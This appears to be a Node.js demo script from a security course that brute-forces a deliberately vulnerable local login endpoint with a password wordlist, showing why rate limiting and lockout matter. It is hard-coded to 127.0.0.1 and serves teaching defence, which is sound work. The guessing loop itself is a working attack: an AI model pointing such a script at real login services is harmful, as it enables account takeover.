/**
 * Attack demo 1 — online password guessing (brute force).
 *
 * Tries a list of common passwords against the vulnerable login until one
 * works. Part 1 has no rate limiting and no account lockout, so nothing
 * stops the guessing. Part 2 will block this with rate limiting + lockout.
 *
 * LOCAL DEMO ONLY: the target is hard-coded to 127.0.0.1 and this script
 * refuses to run against anything else. Use only your own test account.
 *
 * Usage:
 *   node security-tests/brute-force.js <email>
 * Example:
 *   node security-tests/brute-force.js victim@test.local
 */
import { readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { dirname, join } from 'node:path';

const BASE = 'http://127.0.0.1:5000';
if (!BASE.startsWith('http://127.0.0.1')) {
  console.error('Refusing to run: this demo only targets your local machine.');
  process.exit(1);
}

const email = process.argv[2];
if (!email) {
  console.error('Usage: node security-tests/brute-force.js <email>');
  process.exit(1);
}

const here = dirname(fileURLToPath(import.meta.url));
const passwords = readFileSync(join(here, 'wordlist.txt'), 'utf8')
  .split('\n')
  .map((line) => line.trim())
  .filter(Boolean);

console.log(`Target : ${BASE}/api/vulnerable/login`);
console.log(`Account: ${email}`);
console.log(`Trying ${passwords.length} common passwords...\n`);

const started = Date.now();
let attempts = 0;

for (const password of passwords) {
  attempts += 1;
  const res = await fetch(`${BASE}/api/vulnerable/login`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email, password }),
  }).catch(() => null);

  if (!res) {
    console.error('Could not reach the server. Is it running? (npm run dev)');
    process.exit(1);
  }

  if (res.status === 200) {
    const seconds = ((Date.now() - started) / 1000).toFixed(1);
    console.log(`[${attempts}] "${password}" -> SUCCESS`);
    console.log(`\nAccount compromised in ${attempts} attempts (${seconds}s).`);
    console.log('Nothing blocked the guessing: no rate limit, no lockout.');
    process.exit(0);
  }
  console.log(`[${attempts}] "${password}" -> wrong (HTTP ${res.status})`);
}

console.log('\nPassword not in the wordlist. A bigger list would keep going —');
console.log('the system never slows down or locks the account.');
